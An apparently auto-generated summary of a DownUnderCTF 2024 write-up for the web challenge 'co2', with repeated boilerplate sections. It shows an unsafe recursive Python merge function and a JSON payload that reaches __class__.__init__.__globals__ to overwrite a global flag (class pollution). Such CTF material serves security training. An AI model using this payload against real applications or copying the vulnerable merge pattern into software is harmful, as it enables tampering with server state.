# co2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-10B13D40FC6566BA`
> Repository: downunderctf/Challenges_2024_Public
> Original path: web/co2/solve/WRITEUP.md
> Source: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/web/co2/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Challenges 2024 Public
**Difficulty:** 

## Description

Co2 ============ However, in the process of writing the attributes to the destination object, it can also overwrite values for elements outside the scope of the object. More information on this can be found in this article: https://blog.abdulrah33m.com/prototype-pollution-in-python/ There is also a get_flag function which simply checks if the flag value is set to true and returns the flag. However, this value is not directly in control of the user supplied input anywhere. Therefore, the class pollution vulnerability will have to leveraged.

## Concept

Co2 ============ However, in the process of writing the attributes to the destination object, it can also overwrite values for elements outside the scope of the object. More information on this can be found in this article: https://blog.abdulrah33m.com/prototype-pollution-in-python/ There is also a get_flag function which simply checks if the flag value is set to true and returns the flag. However, this value is not directly in control of the user supplied input anywhere. Therefore, the class pollution vulnerability will have to leveraged.

## Objective

Reproduce the documented solution for co2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
# Because we want to dynamically grab the data and save it attributes we can merge it and it *should* create those attribs for the object.
    merge(data, feedback)
    save_feedback_to_disk(feedback)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```py
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
{
    "title":"",
    "content":"",
    "rating":"",
    "referred":"",
   "__class__": {
        "__init__":{
            "__globals__":{
                "flag": "true"
            }
        }
  }
}

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `downunderctf/Challenges_2024_Public`
- Path: `web/co2/solve/WRITEUP.md`
- Commit: `f2797a33d8f5851508f37e854afceedf85eee8a3`
- URL: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/web/co2/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
